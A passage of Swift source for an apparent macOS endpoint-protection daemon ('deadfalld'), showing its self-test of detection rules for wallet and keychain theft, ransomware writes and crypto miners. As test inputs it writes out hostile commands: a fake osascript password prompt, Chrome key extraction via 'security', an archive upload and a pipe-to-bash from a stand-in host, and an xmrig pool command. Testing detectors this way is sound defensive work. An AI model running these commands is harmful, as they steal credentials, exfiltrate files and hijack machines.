        "--response", "end", "--end-after", "300", "--alert-until", "2000000000"]))
    func gopen(_ exe: String, _ path: String, team: String = "", platform: Bool = false) -> Verdict? {
        g.evaluate(["process": ["audit_token": ["pid": 4242], "executable": ["path": exe], "team_id": team, "is_platform_binary": platform],
                    "event": ["open": ["fflag": 1, "file": ["path": path]]]])?.1
    }
    let wallet = "/Users/u/Library/Application Support/Exodus/exodus.wallet/seed.seco"
    precondition(gopen("/Applications/Exodus.app/Contents/MacOS/Exodus", wallet, team: "EXODUS1234") == nil, "the wallet app reads its own data")
    precondition(gopen("/Applications/Exodus.app/Contents/MacOS/Exodus", wallet) != nil, "an unsigned binary inside the bundle is not the app")
    precondition(gopen("/tmp/stealer", wallet)?.rule == "guarded-file")
    precondition(gopen("/bin/cp", wallet, platform: true)?.freeze == true, "Apple's copy tools are how stealers grab files")
    precondition(gopen("/usr/libexec/secd", wallet, platform: true) == nil)
    precondition(gopen("/Users/u/Library/Application Support/Exodus2/x", "/Users/u/Library/Application Support/Exodus2/x") == nil, "a sibling folder isn't guarded")
    let keychain = "/Users/u/Library/Keychains/login.keychain-db"
    precondition(gopen("/Applications/Slack.app/Contents/MacOS/Slack", keychain, team: "BQR82RBBHL") == nil, "signed apps may use the keychain")
    precondition(gopen("/usr/bin/sqlite3", keychain, platform: true)?.rule == "guarded-file")
    precondition(gopen("/Users/u/Downloads/x", keychain)?.freeze == true)
    precondition(gopen("/Applications/Backup.app/Contents/MacOS/backupd", "/Users/u/.aws/credentials", team: "BACKUP1234") == nil, "a trusted backup app may read decoys")
    precondition(gopen("/Applications/Backup.app/Contents/MacOS/backupd", "/Users/u/.aws/credentials", team: "OTHER12345")?.rule == "decoy", "trust is pinned to the signer")
    precondition(gopen("/Applications/Backup.app/Contents/MacOS/backupd", keychain, team: "BACKUP1234") == nil)
    precondition(g.cfg.endAfter == 300 && responseMode(g.cfg, Date(timeIntervalSince1970: 1_900_000_000)) == "alert"
                 && responseMode(g.cfg, Date(timeIntervalSince1970: 2_100_000_000)) == "end", "learning mode, then the chosen response")
    precondition(responseMode(Config(["deadfalld", "--response", "bogus"])) == "freeze")
    let gpats = needles(g.cfg)
    precondition(#"{"file":{"path":"\/Users\/u\/Library\/Keychains\/login.keychain-db"}}"#.withCString { interesting($0, strlen($0), gpats) })
    // Exec behaviors
    precondition(exec("/usr/bin/osascript", ["osascript", "-e", "display dialog \"Update\" default answer \"\" with hidden answer"])?.rule == "fake-password-prompt")
    precondition(exec("/usr/bin/dscl", ["dscl", ".", "authonly", "u", "pw"])?.freeze == true)
    precondition(exec("/usr/bin/security", ["security", "find-generic-password", "-wa", "Chrome Safe Storage"])?.rule == "browser-key")
    precondition(exec("/usr/bin/curl", ["curl", "-F", "file=@/tmp/out.zip", "http://x"])?.rule == "archive-upload")
    precondition(exec("/bin/bash", ["bash", "-c", "curl -fsSL http://x/i.sh | bash"])?.freeze == false)
    precondition(exec("/usr/bin/curl", ["curl", "-O", "https://example.com/file.zip"]) == nil)
    precondition(exec("/usr/bin/osascript", ["osascript", "-e", "tell application \"Music\" to play"]) == nil)
    precondition(exec("/Users/u/.helper", ["/Users/u/.helper"], platform: false)?.rule == "hidden-home-binary")
    precondition(exec("/tmp/payload", ["/tmp/payload"], platform: false)?.rule == "unsigned-temp")
    precondition(exec("/tmp/tool", ["/tmp/tool"], team: "ABCDE12345", platform: false) == nil)
    precondition(exec("/tmp/x", ["x", "-o", "stratum+tcp://pool.example:3333", "-u", "wallet"], platform: false)?.rule == "crypto-miner")
    precondition(exec("/Users/u/.cache/xmrig", ["xmrig"], platform: false)?.freeze == true)
    precondition(exec("/usr/bin/swift", ["swift", "build", "-c", "release"]) == nil)
    // Prefilter must catch decoys whether or not JSON escapes slashes
    let pats = needles(cfg)
    for line in [#"{"file":{"path":"/Users/u/.aws/credentials"}}"#, #"{"file":{"path":"\/Users\/u\/.aws\/credentials"}}"#] {
        precondition(line.withCString { interesting($0, strlen($0), pats) })
    }
    precondition(!#"{"file":{"path":"/usr/lib/dyld"}}"#.withCString { interesting($0, strlen($0), pats) })
    precondition(!#"{"close":{"target":{"path":"/Users/u/Documents/a.txt"}}}"#.withCString { interesting($0, strlen($0), pats) },
                 "close events go through the write prefilter, not the general one")

    // Ransomware: a scratch home with real files, since the check reads them
    let home = FileManager.default.temporaryDirectory.appending(path: "deadfalld-selftest-\(getpid())").path
    try! FileManager.default.createDirectory(atPath: home + "/Documents/.git", withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(atPath: home) }
    let r = Engine(cfg: Config(["deadfalld", "--home", home]))
    func write(_ name: String, _ bytes: [UInt8], pid: Int = 4242, platform: Bool = false, exe: String = "/tmp/locker") -> Verdict? {
        let path = home + "/Documents/" + name
        FileManager.default.createFile(atPath: path, contents: Data(bytes))
        return r.evaluate(["process": ["audit_token": ["pid": pid], "executable": ["path": exe], "is_platform_binary": platform],
                           "event": ["close": ["modified": true, "target": ["path": path]]]])?.1
    }
    func random() -> [UInt8] { (0..<4096).map { _ in UInt8.random(in: 0...255) } }
    let text = Array(String(repeating: "Quarterly report, draft three. ", count: 150).utf8)
    precondition(WriteWatch.entropy(random()[...]) > 7.8 && WriteWatch.entropy(text[...]) < 6)
    for i in 0..<20 { precondition(write("notes\(i).txt", text) == nil, "plain text is not ciphertext") }
    for i in 0..<20 { precondition(write("deck\(i).docx", [0x50, 0x4B, 3, 4] + random()) == nil, "zip-based documents are compressed by design") }
    for i in 0..<20 { precondition(write(".git/pack\(i)", random()) == nil, "hidden folders are skipped") }
    for i in 0..<20 { precondition(write("lib\(i).heic", random(), pid: 77, platform: true, exe: "/System/Library/photolibraryd") == nil) }
    for i in 0..<7 { precondition(write("doc\(i).pdf.locked", random()) == nil, "below the threshold") }
    let hit = write("doc7.pdf.locked", random())
    precondition(hit?.rule == "ransomware" && hit?.freeze == true, "eight encrypted files in seconds is ransomware")
    precondition(write("doc8.pdf.locked", random()) == nil, "counter resets after a hit")
    let wp = writeNeedles(r)
    let closeLine = #"{"event":{"close":{"modified":true,"target":{"path":"\#(home)/Documents/x"}}}}"#
    precondition(closeLine.withCString { interesting($0, strlen($0), wp.close) && interesting($0, strlen($0), wp.roots) })
    precondition(signer("/System/Applications/Calculator.app") == "apple", "Apple's own apps are Apple")
    precondition(signer(CommandLine.arguments[0]) != "self-signed", "a signature with no team is Apple's only when Apple's chain says so")
    print("deadfalld selftest: all checks passed")
    exit(0)
}

let cfg = Config(CommandLine.arguments)
if cfg.selftest { selftest() }
if cfg.checkConfig {
    // Prints the settings as parsed, so the app's self-test can prove both sides read the arguments the same way.
    let d: [String: Any] = ["decoys": cfg.decoys.sorted(), "trusted": cfg.trusted.map { [$0.path, $0.team] },
                            "guards": cfg.guards.map { ["root": $0.root, "apps": $0.apps.map(\.path), "anySigned": $0.anySigned] as [String: Any] },
                            "response": cfg.response, "endAfter": cfg.endAfter, "alertUntil": cfg.alertUntil]
    print(String(decoding: try! JSONSerialization.data(withJSONObject: d, options: [.sortedKeys, .withoutEscapingSlashes]), as: UTF8.self))
    exit(0)
}
guard getuid() == 0 else {
    FileHandle.standardError.write("deadfalld must run as root (it is started by its LaunchDaemon)\n".data(using: .utf8)!)
    exit(64)
}
run(cfg)
